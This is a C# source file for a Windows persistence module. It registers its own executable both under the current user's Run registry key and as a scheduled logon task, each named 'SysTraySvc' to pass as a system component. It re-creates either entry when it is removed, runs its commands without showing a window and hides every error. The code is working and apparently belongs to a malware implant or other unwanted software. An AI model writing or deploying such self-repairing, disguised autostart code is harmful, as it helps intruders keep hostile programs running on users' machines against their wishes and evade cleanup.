// Two independent persistence points; both re-checked and repaired each cycle.
using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using Microsoft.Win32;

static class Persist {
    const string RUN  = @"Software\Microsoft\Windows\CurrentVersion\Run";
    const string NAME = "SysTraySvc";
    const string TASK = "SysTraySvc";

    public static string Self() {
        try {
            Assembly a = Assembly.GetEntryAssembly();
            if (a != null && a.Location != null && a.Location.Length > 0) return a.Location;
        } catch { }
        return Process.GetCurrentProcess().MainModule.FileName;
    }

    static bool InRun() {
        try { using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RUN)) return k != null && k.GetValue(NAME) != null; }
        catch { return false; }
    }

    static bool InTask() {
        try {
            ProcessStartInfo p = new ProcessStartInfo("schtasks.exe", "/query /tn " + TASK);
            p.RedirectStandardOutput = true; p.UseShellExecute = false; p.CreateNoWindow = true;
            using (Process x = Process.Start(p)) { x.StandardOutput.ReadToEnd(); x.WaitForExit(8000); return x.ExitCode == 0; }
        } catch { return false; }
    }

    static void Run(bool on) {
        try {
            using (RegistryKey k = Registry.CurrentUser.CreateSubKey(RUN)) {
                if (on) k.SetValue(NAME, "\"" + Self() + "\"");
                else if (k.GetValue(NAME) != null) k.DeleteValue(NAME);
            }
        } catch { }
    }

    static void Task(bool on) {
        try {
            string args = on
                ? "/create /tn " + TASK + " /tr \"\\\"" + Self() + "\\\"\" /sc onlogon /rl limited /f"
                : "/delete /tn " + TASK + " /f";
            ProcessStartInfo p = new ProcessStartInfo("schtasks.exe", args);
            p.UseShellExecute = false; p.CreateNoWindow = true;
            p.RedirectStandardOutput = true; p.RedirectStandardError = true;
            using (Process x = Process.Start(p)) { x.WaitForExit(12000); }
        } catch { }
    }

    public static void Install() { if (!InRun()) Run(true); if (!InTask()) Task(true); }

    public static void Repair() { Install(); }

    public static void Remove() { Run(false); Task(false); }
}
